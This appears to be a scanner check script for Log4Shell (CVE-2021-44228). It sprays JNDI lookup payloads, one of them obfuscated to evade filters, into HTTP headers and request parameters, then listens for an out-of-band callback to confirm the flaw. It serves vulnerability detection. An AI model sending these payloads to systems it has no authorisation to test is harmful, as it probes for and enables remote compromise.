// Log4Shell (CVE-2021-44228, CWE-917): JNDI lookups written into headers and values; a lookup
// that resolves the host contacts {{oast:log4shell}} (filed when the hit arrives).

fn payloads() {
    [
        "${jndi:ldap://{{oast:log4shell}}/a}",
        "${${lower:j}ndi:${lower:l}dap://{{oast:log4shell}}/a}",
        "${jndi:dns://{{oast:log4shell}}/a}"
    ]
}

fn check(ex) {
    let taken = kg_take(payloads());
    for q in taken {
        kg_blind(ex.id, "", "", #{set_header: ["User-Agent: " + q, "Referer: " + q, "X-Forwarded-For: " + q, "X-Api-Version: " + q, "X-Client-IP: " + q]});
    }
    if taken.len() == 0 {
        return [];
    }
    for p in kg_points(ex, 15) {
        kg_blind(ex.id, p.id, p.value + taken[0], #{});
    }
    []
}
